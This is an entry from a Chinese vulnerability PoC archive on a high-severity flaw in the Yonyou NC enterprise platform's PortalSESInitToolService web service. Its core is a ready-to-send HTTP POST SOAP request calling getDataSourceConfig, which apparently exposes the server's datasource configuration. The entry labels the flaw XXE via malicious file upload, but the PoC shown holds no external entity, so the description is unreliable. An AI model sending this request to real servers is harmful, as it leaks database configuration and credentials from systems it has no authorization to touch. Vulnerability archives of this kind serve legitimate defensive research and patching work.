---
title: 用友 NC /uapws/service/nc.itf.ses.inittool.PortalSESInitToolService XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 用友
product: 用友NC
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/mXYUFsXOtuc_0pUlwJ2BROQZ1V4S8Jj5lp0S4KcNy58CksioQtFhZYRvLWp1h4r5nPxCWfhduxzK7H2DadmvL9VsBgfpZvyA6K6clLiBjZdc1Epkc-b5qwMnrpID4OQ-el9FSmjsqnfev3_iUl7NTAp4SPOS4eQ
references:
- https://www.cnblogs.com/pursue-security/p/17685180.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20NC%20uapws%20wsdl%20XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2549752.html
- https://cn-sec.com/archives/1365356.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://zone.huoxian.cn/d/194-nc
- https://www.cnblogs.com/pursue-security/p/17685157.html
- https://mrxn.net/jswz/yonyou-nc-IServiceEntryPoint-getResult-xxe.html
---

# 用友 NC /uapws/service/nc.itf.ses.inittool.PortalSESInitToolService XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mXYUFsXOtuc_0pUlwJ2BROQZ1V4S8Jj5lp0S4KcNy58CksioQtFhZYRvLWp1h4r5nPxCWfhduxzK7H2DadmvL9VsBgfpZvyA6K6clLiBjZdc1Epkc-b5qwMnrpID4OQ-el9FSmjsqnfev3_iUl7NTAp4SPOS4eQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：用友NC
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

用友 NC 大型企业数字化平台，深度应用新一代数字智能技术，打造开放、互联、融合、智能的一体化平台，聚焦数智化管理、数智化经营、数智化商业等三大企业数智化转型战略方向，提供涵盖数字营销、财务共享、全球司库、智能制造、敏捷供应链、人才管理、智慧协同等18大解决方案，帮助大型企业全面落地数智化。用友 NC 存在 XML 外部实体注入漏洞，该漏洞存在于 /uapws/service/nc.itf.ses.inittool.PortalSESInitToolService 接口中，攻击者可以通过上传恶意文件（如包含XXE攻击的XML文件）来利用该漏洞，可能导致服务器敏感信息泄露或进一步的安全风险。

## PoC

```http
POST /uapws/service/nc.itf.ses.inittool.PortalSESInitToolService HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 244
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.114 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Cache-Control: max-age=0

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:por="http://inittool.ses.itf.nc/PortalSESInitToolService">
 <soapenv:Header/>
 <soapenv:Body>
    <por:getDataSourceConfig/>
 </soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2026/2026_用友-nc-uapws-service-nc-itf-ses-inittool-portalsesinittoolservice-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_用友-nc-uapws-service-nc-itf-ses-inittool-portalsesinittoolservice-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.cnblogs.com/pursue-security/p/17685180.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20NC%20uapws%20wsdl%20XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2549752.html
- https://cn-sec.com/archives/1365356.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://zone.huoxian.cn/d/194-nc
- https://www.cnblogs.com/pursue-security/p/17685157.html
- https://mrxn.net/jswz/yonyou-nc-IServiceEntryPoint-getResult-xxe.html
